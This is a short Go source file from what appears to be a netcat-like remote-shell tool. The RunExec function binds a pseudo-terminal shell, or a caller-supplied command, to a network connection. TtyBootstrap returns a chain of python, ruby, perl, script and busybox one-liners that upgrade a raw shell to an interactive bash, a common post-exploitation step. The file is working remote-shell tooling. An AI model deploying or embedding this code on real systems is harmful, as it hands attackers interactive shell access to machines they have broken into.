package exec

import (
	"net"
	"strconv"

	"ecat/internal/pty"
	"ecat/internal/term"
)

func RunExec(conn net.Conn, eCmd, cCmd string, ptyFlg bool, shellPath string) {
	if ptyFlg {
		shell := pty.FirstShell(shellPath)
		if cCmd != "" {
			shell = "/bin/sh -c " + cCmd
		} else if eCmd != "" {
			shell = eCmd
		}
		pty.RunExecPTY(conn, shell)
		return
	}
}

func TtyBootstrap() string {
	rows, cols := term.TermSize()
	return "export TERM=xterm; stty rows " + strconv.Itoa(rows) + " cols " + strconv.Itoa(cols) + " 2>/dev/null; " +
		"python3 -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"python -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"ruby -e \"require 'pty'; PTY.spawn('/bin/bash') { |r,w,pid| STDOUT.write(r.read) }\" 2>/dev/null || " +
		"perl -e 'use IO::Pty; my $p=IO::Pty->new; my $pid=fork; if($pid==0){$p->login_tty; exec @ARGV;} $p->read(1);' /bin/bash 2>/dev/null || " +
		"unbuffer /bin/bash 2>/dev/null || " +
		"script -qc /bin/bash /dev/null 2>/dev/null || " +
		"busybox script -qc /bin/bash /dev/null 2>/dev/null || " +
		"/bin/bash 2>/dev/null || /bin/sh\n"
}